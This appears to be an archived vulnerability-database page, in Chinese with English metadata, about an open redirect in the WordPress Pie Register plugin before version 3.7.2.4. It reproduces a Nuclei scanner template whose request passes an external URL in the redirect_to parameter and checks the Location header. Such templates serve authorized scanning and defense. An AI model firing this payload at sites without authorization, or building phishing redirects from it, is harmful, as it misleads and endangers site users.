---
title: 'pieregister-open-redirect: WordPress Pie Register < 3.7.2.4 - Open Redirect'
cve: ''
severity: 低危
type: ''
vendor: genetechsolutions
product: WordPress Pie Register
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/pieregister-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/Htb6lTId1N3qNustzzfShQCDzwVIvICWhMjpBoSNaJZnx9mJWxbBFW0N59yosnf-DhDstYhi1nj4GFWwLI-iav294dMD5HWZMnSY73oifP-sFqBrttymKQ
references:
- https://wpscan.com/vulnerability/f6efa32f-51df-44b4-bbba-e67ed5785dd4/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/pieregister-open-redirect.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/pie-register/pie-register-user-registration-forms-invitation-based-registrations-custom-login-payments-3723-open-redirect
- https://vdp.patchstack.com/database/wordpress/plugin/pie-register/vulnerability/wordpress-pie-register-plugin-3-7-2-3-open-redirect-vulnerability
- https://s4e.io/tools/wordpress-pie-register-open-redirect
---

# pieregister-open-redirect: WordPress Pie Register < 3.7.2.4 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Htb6lTId1N3qNustzzfShQCDzwVIvICWhMjpBoSNaJZnx9mJWxbBFW0N59yosnf-DhDstYhi1nj4GFWwLI-iav294dMD5HWZMnSY73oifP-sFqBrttymKQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Pie Register
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Pie Register < 3.7.2.4 is susceptible to an open redirect vulnerability because the plugin passes unvalidated user input to the wp_redirect() function.

## PoC

```yaml
id: pieregister-open-redirect

info:
  name: WordPress Pie Register < 3.7.2.4 - Open Redirect
  author: 0x_Akoko
  severity: low
  description: WordPress Pie Register < 3.7.2.4 is susceptible to an open redirect vulnerability because the plugin passes unvalidated user input to the wp_redirect() function.
  reference:
    - https://wpscan.com/vulnerability/f6efa32f-51df-44b4-bbba-e67ed5785dd4
    - https://wordpress.org/plugins/pie-register/
  classification:
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: redirect,wp-plugin,pieregister,wpscan,wordpress,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?piereg_logout_url=true&redirect_to=https://interact.sh"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
# digest: 490a004630440220425a16b761d7fad06d43debe03b75d7ab5bc726c88bcf58c5b6411d45ccdf9d8022056b25ac6f81bfdc78c5fe4b3fdadc3ef0544b3bc5f8c1ae38049cb39789bd553:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pieregister-open-redirect-wordpress-pie-register-3-7-2-4-open-redirect.yaml`](../../pocs/2025/2025_pieregister-open-redirect-wordpress-pie-register-3-7-2-4-open-redirect.yaml)


## 参考链接

- https://wpscan.com/vulnerability/f6efa32f-51df-44b4-bbba-e67ed5785dd4/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/pieregister-open-redirect.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/pie-register/pie-register-user-registration-forms-invitation-based-registrations-custom-login-payments-3723-open-redirect
- https://vdp.patchstack.com/database/wordpress/plugin/pie-register/vulnerability/wordpress-pie-register-plugin-3-7-2-3-open-redirect-vulnerability
- https://s4e.io/tools/wordpress-pie-register-open-redirect
